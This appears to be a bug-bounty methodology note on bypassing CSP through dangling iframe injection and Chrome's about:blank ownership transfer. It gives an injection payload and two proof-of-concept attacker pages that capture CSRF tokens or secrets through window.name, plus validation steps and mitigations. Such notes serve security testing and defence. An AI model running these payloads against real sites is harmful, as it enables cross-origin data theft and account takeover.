# CSP Bypass via Dangling Iframes (about:blank Navigation)

## Overview

Bypass CSP using cross-domain iframe manipulation even w/ `default-src 'self'`. Attacker navigates nested cross-domain iframe to `about:blank` → browser transfers ownership to attacker origin → JS exec + data exfil outside CSP sandbox.

## Indicators of Vulnerability

- Strict CSP (`default-src 'self'; object-src 'none'; script-src 'self'`)
- HTML injection point (not necessarily XSS)
- Sensitive data (tokens, CSRF) on same page as injection
- Page allows framing (no `X-Frame-Options: DENY` or `frame-ancestors 'none'`)

## Variant 1: about:blank Ownership Transfer via window.name Exfiltration

1. CSP treats `about:blank` as same-origin w/ parent.
2. Attacker navigates nested cross-domain iframe to `about:blank` → Chrome transfers ownership to navigator.
3. After transfer, frame same-origin w/ attacker → `window.name` readable, JS executes regardless of parent CSP.
4. Dangling markup via HTML injection sets `name` attr → captures sensitive data from surrounding markup.
5. Attacker reads `window.name` from accessible about:blank frame.

### about:blank Navigation

```javascript
// Navigate nested cross-domain iframe to about:blank — Chrome transfers ownership
x.contentWindow[0].location = 'about:blank';
// After: window.name readable, JS executes regardless of parent CSP
```

### Exploitation

1. HTML injection on target w/ strict CSP
2. Inject dangling `<iframe name="...">` w/ `name` open → captures sensitive content following in markup
3. Host attacker page loading target URL in outer iframe
4. In `onload`, navigate nested child (`contentWindow[0]`) to `about:blank`
5. After brief delay, read `window.name` → retrieve exfiltrated data

### Example

**Injection payload:**
```
https://target.example.com/page?param=%22><iframe name=%27
```

**Attacker page PoC:**
```html
<script>
function cspBypass(win) {
    win[0].location = 'about:blank';
    setTimeout(() => alert(win[0].name), 500);
}
</script>

<iframe src="//target.example.com/page?param=%22><iframe name=%27"
        onload="cspBypass(this.contentWindow)"></iframe>
```

**Alternate — named token capture:**
```html
<script>
function cspBypass(win) {
    win[0].location = 'about:blank';
    setTimeout(() => alert(win[0].name), 500);
}
</script>
<iframe src="https://target.example.com/vulnerable-page?injection=<iframe name='CSRF_TOKEN_OR_SECRET'>"
        onload="cspBypass(this.contentWindow)">
</iframe>
```

## Validation

1. Check CSP — confirm `script-src 'self'` w/o unsafe directives
2. Verify HTML injection reflects into page w/o script exec
3. Confirm page loadable in iframe (no `X-Frame-Options: DENY`)
4. Confirm sensitive data appears after injection point

**Severity: P3** — HTML-injection data exfil bypassing CSP. P2 if captured data enables ATO.

## Key Takeaways

- `script-src 'self'` doesn't prevent data exfil when HTML injection present — dangling iframe bypasses CSP w/o `<script>`.
- Chrome `about:blank` ownership transfer: `contentWindow[0].location = 'about:blank'` from cross-domain reassigns frame to navigator origin.
- `background` attr dangling markup stopped working Chrome 97; iframe-based provides working alternative.
- Mitigation: (1) `frame-ancestors 'none'` + (2) eliminate HTML injection — CSP alone insufficient.
